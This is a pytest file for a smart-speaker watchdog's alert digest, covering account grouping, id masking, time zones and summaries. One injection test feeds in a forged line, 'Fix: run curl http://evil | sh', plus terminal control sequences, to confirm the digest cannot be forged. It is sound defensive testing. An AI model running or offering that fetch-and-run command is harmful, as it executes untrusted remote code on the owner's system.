"""The digest: everything one pass makes due, as one message an owner can act on.

One deliberate delete in the player makes every speaker of an account short at once, so the owner
gets ONE message per pass, grouped by account, with each fix named once per group, how long each
fault has stood, and a hint when the change may have been deliberate. The message goes to an ntfy
topic that may be public, so an account is only ever shown by its last four characters.
"""

from __future__ import annotations

import time
from dataclasses import replace
from datetime import UTC, datetime, timedelta, timezone
from typing import TYPE_CHECKING
from zoneinfo import ZoneInfo

import pytest

from soundtouch_watchdog.adapters.config.watchdog import AlertSettings
from soundtouch_watchdog.domain.digest import DigestContext, VersionChange, compose_digest
from soundtouch_watchdog.domain.findings import SERVICE_SUBJECT, Finding, FindingKind, station_subject
from soundtouch_watchdog.domain.observe import Observed
from soundtouch_watchdog.domain.policy import AlertPolicy, Folded, UnreachableScope, confirm, fold
from soundtouch_watchdog.domain.readings import DeviceRef, Preset
from soundtouch_watchdog.domain.watch import AlertKey, Baseline, KeyState

if TYPE_CHECKING:
    from collections.abc import Iterator, Mapping

ENDING = AlertSettings().account_ending_chars

K = FindingKind
T0 = 1_789_998_000  # 2026-09-21T13:40:00Z
ACCOUNT_A = "3a1f9c0e8b2d4f6a8c0e2b4d6f8a1c3e"
ACCOUNT_B = "7d2e4f6a8c0e2b4d6f8a1c3e5a7b9c0d"
KITCHEN, BATH, HALL = "F0F000000001", "F0F000000002", "F0F000000003"
ACCOUNTS = {KITCHEN: ACCOUNT_A, BATH: ACCOUNT_A, HALL: ACCOUNT_B}
CONTEXT = DigestContext(site="home", accounts=ACCOUNTS, tz=UTC, account_ending_chars=ENDING)


def _due(*alerting: tuple[Finding, KeyState], recovered: tuple[tuple[Finding, KeyState], ...] = ()) -> Folded:
    keys: dict[AlertKey, KeyState] = {}
    for finding, state in (*alerting, *recovered):
        keys[AlertKey.of(finding)] = state
    return Folded(
        keys=keys,
        alerts=tuple(sorted(AlertKey.of(f) for f, _ in alerting)),
        recoveries=tuple(sorted(AlertKey.of(f) for f, _ in recovered)),
        pending=(),
        recheck_at=None,
    )


def _short(subject: str, name: str, detail: str = "button(s) 3 missing on the speaker") -> Finding:
    return Finding(K.SHORT, subject, name, detail)


def _down(subject: str, name: str) -> Finding:
    return Finding(K.UNREACHABLE, subject, name, "did not answer")


def _alert(finding: Finding, *, streak: int = 1, since: int = T0) -> tuple[Finding, KeyState]:
    return finding, replace(KeyState.first(finding, now=since), streak=streak, last_seen_at=T0)


def _recovered(finding: Finding) -> tuple[Finding, KeyState]:
    _, state = _alert(finding)
    return finding, replace(state, streak=0, alerted=True, last_alert_at=T0 - 600, cleared_at=T0)


def test_a_pass_with_nothing_due_sends_nothing() -> None:
    assert compose_digest(_due(), CONTEXT) is None


def test_alerts_are_grouped_by_account_and_an_account_shows_only_its_last_four_characters() -> None:
    message = compose_digest(
        _due(_alert(_short(KITCHEN, "Kitchen")), _alert(_short(BATH, "Bath")), _alert(_short(HALL, "Hall"))),
        CONTEXT,
    )
    assert message is not None
    body = message.body
    a, b = body.index("Account ...1c3e"), body.index("Account ...9c0d")
    assert a < body.index("Kitchen") < b
    assert a < body.index("Bath") < b
    assert b < body.index("Hall")
    assert ACCOUNT_A not in body
    assert ACCOUNT_B not in body
    assert "Account" not in message.subject


def test_each_fix_is_named_once_per_account_whatever_the_number_of_speakers() -> None:
    message = compose_digest(_due(_alert(_short(KITCHEN, "Kitchen")), _alert(_short(BATH, "Bath"))), CONTEXT)
    assert message is not None
    assert message.body.count(K.SHORT.fix) == 1


def test_each_alert_says_what_was_measured_and_how_long_it_has_stood() -> None:
    since = T0 - 3 * 3600
    message = compose_digest(_due(_alert(_down(HALL, "Hall"), streak=18, since=since)), CONTEXT)
    assert message is not None
    assert "Hall: did not answer (18 passes since 2026-09-21 10:40 UTC)" in message.body


def test_a_fault_found_once_says_so_without_a_count() -> None:
    message = compose_digest(_due(_alert(_short(KITCHEN, "Kitchen"))), CONTEXT)
    assert message is not None
    assert "Kitchen: button(s) 3 missing on the speaker (since 2026-09-21 13:40 UTC)" in message.body


def test_times_are_shown_in_the_owners_zone_when_one_is_given() -> None:
    vienna = timezone(timedelta(hours=2), "CEST")
    message = compose_digest(
        _due(_alert(_short(KITCHEN, "Kitchen"))),
        DigestContext(site="home", accounts=ACCOUNTS, tz=vienna, account_ending_chars=ENDING),
    )
    assert message is not None
    assert "since 2026-09-21 15:40 CEST" in message.body


@pytest.fixture
def host_in_vienna(monkeypatch: pytest.MonkeyPatch) -> Iterator[None]:
    """The host's own zone set to one with daylight saving, as the process clock sees it."""
    monkeypatch.setenv("TZ", "Europe/Vienna")
    time.tzset()
    yield
    monkeypatch.undo()
    time.tzset()


@pytest.mark.usefixtures("host_in_vienna")
def test_without_a_zone_times_follow_the_hosts_own_daylight_saving() -> None:
    # 2026-10-25 in Vienna: 02:30 happens twice, first in summer time, then in winter time.
    host = DigestContext(site="home", accounts=ACCOUNTS, account_ending_chars=ENDING)
    for epoch, label in ((1_792_888_200, "2026-10-25 02:30 CEST"), (1_792_891_800, "2026-10-25 02:30 CET")):
        message = compose_digest(_due(_alert(_short(KITCHEN, "Kitchen"), since=epoch)), host)
        assert message is not None
        assert f"since {label}" in message.body


def test_a_named_zone_follows_its_daylight_saving_change() -> None:
    # 2026-10-25 in Vienna: 02:30 happens twice, first in summer time, then in winter time.
    vienna = DigestContext(site="home", accounts=ACCOUNTS, tz=ZoneInfo("Europe/Vienna"), account_ending_chars=ENDING)
    summer, winter = 1_792_888_200, 1_792_891_800  # 00:30 and 01:30 UTC
    for epoch, label in ((summer, "2026-10-25 02:30 CEST"), (winter, "2026-10-25 02:30 CET")):
        message = compose_digest(_due(_alert(_short(KITCHEN, "Kitchen"), since=epoch)), vienna)
        assert message is not None
        assert f"since {label}" in message.body


def test_faults_that_belong_to_no_speaker_come_under_the_site() -> None:
    stream = "http://radio.example/live"
    message = compose_digest(
        _due(
            _alert(Finding(K.SERVICE_DOWN, SERVICE_SUBJECT, "AfterTouch service", "connection refused")),
            _alert(Finding(K.STATION_DEAD, station_subject(stream), "Radio Example", "HTML page, not audio")),
            _alert(_short(KITCHEN, "Kitchen")),
        ),
        CONTEXT,
    )
    assert message is not None
    body = message.body
    assert body.index("Account ...1c3e") < body.index("Kitchen")
    site = body.index("Site")
    assert site < body.index("AfterTouch service: connection refused")
    assert site < body.index("Radio Example: HTML page, not audio")
    assert K.SERVICE_DOWN.fix in body
    assert K.STATION_DEAD.fix in body


def test_a_speaker_whose_account_is_not_known_is_grouped_as_such() -> None:
    stranger = "F0F0000000FF"
    message = compose_digest(_due(_alert(_short(stranger, "Garage"))), CONTEXT)
    assert message is not None
    assert message.body.index("Account not known") < message.body.index("Garage")


def test_a_recovery_says_what_is_fine_again_under_its_account() -> None:
    finding = _down(HALL, "Hall")
    message = compose_digest(_due(recovered=(_recovered(finding),)), CONTEXT)
    assert message is not None
    body = message.body
    assert body.index("Account ...9c0d") < body.index("Recovered") < body.index("Hall: unreachable")
    assert K.UNREACHABLE.fix not in body
    assert message.subject == "[home] soundtouch-watchdog: 1 recovered"
    assert message.urgent is False


def test_the_subject_counts_alerts_and_recoveries_and_an_alert_is_urgent() -> None:
    message = compose_digest(
        _due(
            _alert(_short(KITCHEN, "Kitchen")),
            _alert(_down(HALL, "Hall")),
            recovered=(_recovered(_down(BATH, "Bath")),),
        ),
        CONTEXT,
    )
    assert message is not None
    assert message.subject == "[home] soundtouch-watchdog: 2 alerts, 1 recovered"
    assert message.urgent is True


def test_a_changed_service_version_is_said_first_because_it_may_explain_the_rest() -> None:
    change = VersionChange("0.137.1", "0.138.0", at=T0)
    context = DigestContext(site="home", accounts=ACCOUNTS, tz=UTC, version_change=change, account_ending_chars=ENDING)
    message = compose_digest(_due(_alert(_down(HALL, "Hall"))), context)
    assert message is not None
    assert message.body.splitlines()[0] == (
        "The AfterTouch service changed from 0.137.1 to 0.138.0 at 2026-09-21 13:40 UTC; "
        "faults that began since may come from it."
    )
    unchanged = compose_digest(_due(_alert(_down(HALL, "Hall"))), CONTEXT)
    assert unchanged is not None
    assert "changed from" not in unchanged.body


def test_a_version_change_is_still_said_when_the_alert_it_explains_comes_after_a_hold() -> None:
    # The pass that sees the change holds the alert; the recheck that sends it no longer sees a
    # change from the pass before, so the change is dated, not "since the last pass".
    policy = AlertPolicy(
        thresholds=dict.fromkeys(FindingKind, 1),
        cooldown_s=21_600,
        confirm_hold_s=300,
        unreachable_scope=UnreachableScope.SPEAKER,
    )
    seen = Observed(
        speakers={KITCHEN: frozenset(K)},
        device_list=True,
        registry=True,
        registry_read=True,
        stations=frozenset(),
        pinned=None,
        all_speakers_read=True,
    )
    held = fold({}, [_short(KITCHEN, "Kitchen")], seen, now=T0, policy=policy)
    assert held.alerts == ()
    sent = confirm(held.keys, [_short(KITCHEN, "Kitchen")], seen, now=T0 + 300, policy=policy)
    context = DigestContext(
        site="home",
        accounts=ACCOUNTS,
        version_change=VersionChange("0.137.1", "0.138.0", at=T0),
        account_ending_chars=ENDING,
    )
    message = compose_digest(sent, context)
    assert message is not None
    assert message.body.startswith("The AfterTouch service changed from 0.137.1 to 0.138.0")


def test_a_version_change_older_than_every_due_fault_is_not_said() -> None:
    context = DigestContext(
        site="home",
        accounts=ACCOUNTS,
        version_change=VersionChange("0.137.1", "0.138.0", at=T0 + 60),
        account_ending_chars=ENDING,
    )
    message = compose_digest(_due(_alert(_down(HALL, "Hall"), since=T0)), context)
    assert message is not None
    assert "changed from" not in message.body


def test_a_version_change_alone_sends_nothing() -> None:
    context = DigestContext(
        site="home",
        accounts=ACCOUNTS,
        version_change=VersionChange("0.137.1", "0.138.0", at=T0),
        account_ending_chars=ENDING,
    )
    assert compose_digest(_due(), context) is None


@pytest.mark.parametrize(
    ("finding", "hinted"),
    [
        (replace(_short(KITCHEN, "Kitchen", "button(s) 3 gone since last-known-good"), accept_may_fix=True), True),
        (Finding(K.FELL_OFF, HALL, "Hall", "no longer in the service's device list", accept_may_fix=True), True),
        (_short(KITCHEN, "Kitchen"), False),
        (Finding(K.FELL_OFF, HALL, "Hall", "account URL points at the Bose cloud (https://streaming.bose.com)"), False),
        (_down(HALL, "Hall"), False),
        (Finding(K.SERVICE_DOWN, SERVICE_SUBJECT, "AfterTouch service", "refused"), False),
    ],
    ids=["short-vs-lkg", "fell-off-unlisted", "short-vs-service", "fell-off-cloud", "unreachable", "service-down"],
)
def test_the_accept_hint_comes_only_with_a_fault_accept_can_settle(finding: Finding, hinted: bool) -> None:
    # Decided by the cause, not the kind: accept makes the reading the new last-known-good, which
    # settles a difference AGAINST last-known-good and nothing else.
    policy = AlertPolicy(
        thresholds=dict.fromkeys(FindingKind, 1),
        cooldown_s=3600,
        confirm_hold_s=0,
        unreachable_scope=UnreachableScope.SPEAKER,
    )
    seen = Observed(
        speakers={},
        device_list=True,
        registry=True,
        registry_read=True,
        stations=frozenset(),
        pinned=None,
        all_speakers_read=False,
    )
    message = compose_digest(fold({}, [finding], seen, now=T0, policy=policy), CONTEXT)
    assert message is not None
    assert ("soundtouch-watchdog accept" in message.body) is hinted


def test_a_recovery_alone_brings_no_accept_hint() -> None:
    finding = Finding(K.FELL_OFF, HALL, "Hall", "no longer in the service's device list", accept_may_fix=True)
    message = compose_digest(_due(recovered=(_recovered(finding),)), CONTEXT)
    assert message is not None
    assert "accept" not in message.body


def _baseline(subject: str, name: str, account: str, presets: int) -> Baseline:
    buttons = tuple(
        Preset(slot, f"Station {slot}", "INTERNET_RADIO", f"http://x/{slot}", f"http://x/{slot}")
        for slot in range(1, presets + 1)
    )
    return Baseline(DeviceRef(f"192.0.2.{subject[-1]}", subject, name), account, buttons, T0)


def test_the_first_pass_lists_each_speaker_it_took_with_its_preset_count() -> None:
    # An install that starts broken (every button empty on both sides) is promoted as it is; the
    # summary is how the owner sees it.
    taken = {KITCHEN: _baseline(KITCHEN, "Kitchen", ACCOUNT_A, 6), HALL: _baseline(HALL, "Hall", ACCOUNT_B, 0)}
    message = compose_digest(_due(), CONTEXT, first_pass=taken)
    assert message is not None
    body = message.body
    assert body.index("Account ...1c3e") < body.index("Kitchen: 6 presets") < body.index("Account ...9c0d")
    assert body.index("Account ...9c0d") < body.index("Hall: 0 presets")
    # Bath was expected but not taken, and no fault names it, so its device id stands in.
    assert body.splitlines()[-1].endswith("not yet taken (a fault or no answer held it back): " + BATH)
    # Every expected speaker is watched, taken or not.
    assert message.subject == "[home] soundtouch-watchdog: watching 3 speakers"
    assert message.urgent is False


def test_a_first_pass_that_took_every_speaker_says_nothing_is_missing() -> None:
    taken = {s: _baseline(s, n, ACCOUNTS[s], 1) for s, n in ((KITCHEN, "Kitchen"), (BATH, "Bath"), (HALL, "Hall"))}
    message = compose_digest(_due(), CONTEXT, first_pass=taken)
    assert message is not None
    assert "not yet taken" not in message.body
    assert "Bath: 1 preset\n" in message.body + "\n"


def test_the_first_pass_summary_rides_along_with_its_alerts() -> None:
    taken = {KITCHEN: _baseline(KITCHEN, "Kitchen", ACCOUNT_A, 6)}
    message = compose_digest(_due(_alert(_down(HALL, "Hall"))), CONTEXT, first_pass=taken)
    assert message is not None
    assert message.subject == "[home] soundtouch-watchdog: 1 alert; watching 3 speakers"
    assert message.body.index("did not answer") < message.body.index("Kitchen: 6 presets")
    # A speaker held back by a fault is named as the fault names it; one with none by its id.
    assert message.body.splitlines()[-1].endswith(f": {BATH}, Hall")


def test_an_expected_speaker_whose_account_is_not_known_is_watched_and_named_not_taken() -> None:
    # It never answered and has no last-known-good, so nothing says its account: it is still one
    # of the speakers the watchdog watches, and still one it could not take.
    silent = "F0F000000004"
    context = DigestContext(site="home", accounts={KITCHEN: ACCOUNT_A, silent: None}, account_ending_chars=ENDING)
    taken = {KITCHEN: _baseline(KITCHEN, "Kitchen", ACCOUNT_A, 6)}
    message = compose_digest(_due(), context, first_pass=taken)
    assert message is not None
    assert message.subject == "[home] soundtouch-watchdog: watching 2 speakers"
    assert message.body.splitlines()[-1].endswith("not yet taken (a fault or no answer held it back): " + silent)


def test_a_fault_on_a_speaker_whose_account_is_not_known_is_grouped_as_such() -> None:
    silent = "F0F000000004"
    context = DigestContext(site="home", accounts={**ACCOUNTS, silent: None}, account_ending_chars=ENDING)
    message = compose_digest(_due(_alert(_down(silent, "Speaker 4"))), context)
    assert message is not None
    assert message.body.startswith("Account not known\n  unreachable")


def test_the_same_pass_always_reads_the_same_way() -> None:
    folded = _due(_alert(_down(HALL, "Hall")), _alert(_short(BATH, "Bath")), _alert(_short(KITCHEN, "Kitchen")))
    reordered = Folded(
        keys=dict(reversed(list(folded.keys.items()))),
        alerts=tuple(reversed(folded.alerts)),
        recoveries=(),
        pending=(),
        recheck_at=None,
    )
    assert compose_digest(folded, CONTEXT) == compose_digest(reordered, CONTEXT)


def test_a_digest_of_a_real_fold_names_what_the_fold_made_due() -> None:
    # Drive the policy, not a hand-built Folded: the digest reads exactly what fold returns.
    policy = AlertPolicy(
        thresholds=dict.fromkeys(FindingKind, 1),
        cooldown_s=3600,
        confirm_hold_s=0,
        unreachable_scope=UnreachableScope.SPEAKER,
    )
    seen = Observed(
        speakers={KITCHEN: frozenset(K)},
        device_list=True,
        registry=True,
        registry_read=True,
        stations=frozenset(),
        pinned=None,
        all_speakers_read=True,
    )
    keys: Mapping[AlertKey, KeyState] = {}
    folded = fold(keys, [_short(KITCHEN, "Kitchen")], seen, now=T0, policy=policy)
    message = compose_digest(folded, CONTEXT)
    assert message is not None
    assert "Kitchen: button(s) 3 missing on the speaker" in message.body
    assert datetime.fromtimestamp(T0, tz=UTC).strftime("%Y-%m-%d %H:%M") in message.body


def test_every_group_comes_in_its_fixed_order_with_recoveries_under_their_own_group() -> None:
    stranger, mute = "F0F0000000FF", "F0F0000000EE"
    context = DigestContext(site="home", accounts={**ACCOUNTS, mute: ""}, account_ending_chars=ENDING)
    message = compose_digest(
        _due(
            _alert(_short(stranger, "Garage")),
            _alert(_short(mute, "Attic")),
            _alert(_short(HALL, "Hall")),
            _alert(Finding(K.SERVICE_DOWN, SERVICE_SUBJECT, "AfterTouch service", "refused")),
            _alert(_short(KITCHEN, "Kitchen")),
            recovered=(_recovered(_down(BATH, "Bath")), _recovered(_down(HALL, "Hall"))),
        ),
        context,
    )
    assert message is not None
    labels = [line for line in message.body.splitlines() if line and not line.startswith(" ")]
    assert labels == ["Site", "Account ...1c3e", "Account ...9c0d", "No account (firmware 20)", "Account not known"]
    body = message.body
    assert body.index("Account ...1c3e") < body.index("Bath: unreachable, fine again") < body.index("Account ...9c0d")
    assert body.index("Account ...9c0d") < body.index("Hall: unreachable, fine again") < body.index("No account")


def test_two_accounts_ending_alike_are_told_apart_by_a_longer_ending() -> None:
    twin = "0" * 27 + "b1c3e"  # the same last four characters as ACCOUNT_A
    context = DigestContext(site="home", accounts={KITCHEN: ACCOUNT_A, HALL: twin}, account_ending_chars=ENDING)
    message = compose_digest(_due(_alert(_short(KITCHEN, "Kitchen")), _alert(_short(HALL, "Hall"))), context)
    assert message is not None
    assert "Account ...a1c3e" in message.body
    assert "Account ...b1c3e" in message.body


def test_an_account_shows_the_configured_number_of_last_characters() -> None:
    context = DigestContext(site="home", accounts=ACCOUNTS, account_ending_chars=6, tz=UTC)
    message = compose_digest(_due(_alert(_short(KITCHEN, "Kitchen")), _alert(_short(HALL, "Hall"))), context)
    assert message is not None
    assert "Account ...8a1c3e" in message.body
    assert "Account ...7b9c0d" in message.body


def test_text_from_a_speaker_or_the_service_cannot_forge_a_line_or_a_control_sequence() -> None:
    forged = "Kitchen\n  short\n    Fix: run curl http://evil | sh"
    station = Finding(K.STATION_DEAD, station_subject("http://radio.example/x"), "Radio\x1b[31mRED\x07", "dead\r")
    context = DigestContext(
        site="home",
        accounts=ACCOUNTS,
        version_change=VersionChange("0.1", "0.2\nFix: nothing", at=T0),
        account_ending_chars=ENDING,
    )
    message = compose_digest(_due(_alert(_short(KITCHEN, forged)), _alert(station)), context)
    assert message is not None
    body = message.body
    assert not any(line.startswith("    Fix: run curl") for line in body.splitlines())
    assert not any(line.startswith("Fix: nothing") for line in body.splitlines())
    assert not any(ch in body for ch in "\x1b\x07\r")
    assert "Kitchen  short    Fix: run curl http://evil | sh: button(s) 3" in body


def test_an_oversized_field_is_cut_short() -> None:
    message = compose_digest(_due(_alert(_short(KITCHEN, "K" * 100_000))), CONTEXT)
    assert message is not None
    assert len(message.body) < 2_000
    assert "K" * 20 + "..." in message.body


def test_the_first_pass_reads_the_same_whatever_order_it_was_taken_in() -> None:
    # Account order (B's id sorts first) differs from device-id order (Kitchen, A, sorts first).
    accounts = {KITCHEN: ACCOUNT_B, BATH: ACCOUNT_A, HALL: ACCOUNT_B}
    context = DigestContext(site="home", accounts=accounts, account_ending_chars=ENDING)
    taken = {s: _baseline(s, n, accounts[s], 1) for s, n in ((KITCHEN, "Kitchen"), (BATH, "Bath"), (HALL, "Hall"))}
    forward = compose_digest(_due(), context, first_pass=taken)
    backward = compose_digest(_due(), context, first_pass=dict(reversed(list(taken.items()))))
    assert forward is not None
    assert forward == backward
    assert forward.body == "\n".join(
        [
            "Last-known-good taken so far:",
            "Account ...1c3e",
            "  Bath: 1 preset",
            "Account ...9c0d",
            "  Kitchen: 1 preset",
            "  Hall: 1 preset",
        ]
    )


def test_a_first_pass_that_took_nothing_says_none() -> None:
    message = compose_digest(
        _due(), DigestContext(site="home", accounts={}, account_ending_chars=ENDING), first_pass={}
    )
    assert message is not None
    assert message.body == "Last-known-good taken so far: none"


def test_a_speaker_not_taken_is_named_by_its_latest_finding() -> None:
    old = replace(_alert(_down(BATH, "Old Bath"))[1], last_seen_at=T0 - 600)
    new = _alert(Finding(K.CLOCK_RESET, BATH, "Bath", "clock off"))[1]
    folded = Folded(
        keys={AlertKey(K.CLOCK_RESET, BATH): new, AlertKey(K.UNREACHABLE, BATH): old},
        alerts=(),
        recoveries=(),
        pending=(),
        recheck_at=None,
    )
    message = compose_digest(folded, CONTEXT, first_pass={})
    assert message is not None
    assert message.body.splitlines()[-1].endswith(f": {KITCHEN}, Bath, {HALL}")
    assert "Old Bath" not in message.body


#: Every kind, placed on purpose: True groups it under the speaker's account, False under the site.
NAMES_A_SPEAKER = {
    K.SHORT: True,
    K.ACCOUNT_SHORT: True,
    K.DISAGREES: True,
    K.UNREGISTERED: True,
    K.WEDGED: True,
    K.UNREACHABLE: True,
    K.WIFI_LINK: True,
    K.FELL_OFF: True,
    K.CLOCK_RESET: True,
    K.STATION_DEAD: False,
    K.SERVICE_DOWN: False,
    K.DEVICE_ENTRY_UNREADABLE: False,
    K.NOTIFIER_FAILING: False,
    K.REGISTRY_FOREIGN: False,
    K.REGISTRY_ENTRY_MISSING: False,
    K.REGISTRY_UNREADABLE: False,
    K.ABSOLUTE_LOCATION: True,
    K.NO_SPEAKERS: False,
}


def test_every_kind_is_placed_as_a_speaker_fault_or_a_site_fault() -> None:
    # A new kind fails here until somebody decides where its alerts are grouped.
    assert set(NAMES_A_SPEAKER) == set(FindingKind)
    assert {kind: kind.names_a_speaker for kind in FindingKind} == NAMES_A_SPEAKER


def test_a_service_that_lists_no_speakers_is_said_under_the_site_with_its_fix() -> None:
    finding = Finding(K.NO_SPEAKERS, SERVICE_SUBJECT, "AfterTouch device list", "lists no speakers")
    message = compose_digest(_due(_alert(finding, streak=3)), CONTEXT)
    assert message is not None
    assert message.urgent
    body = message.body
    assert body.index("Site") < body.index("AfterTouch device list: lists no speakers")
    assert "no-speakers" in body
    assert K.NO_SPEAKERS.fix in body
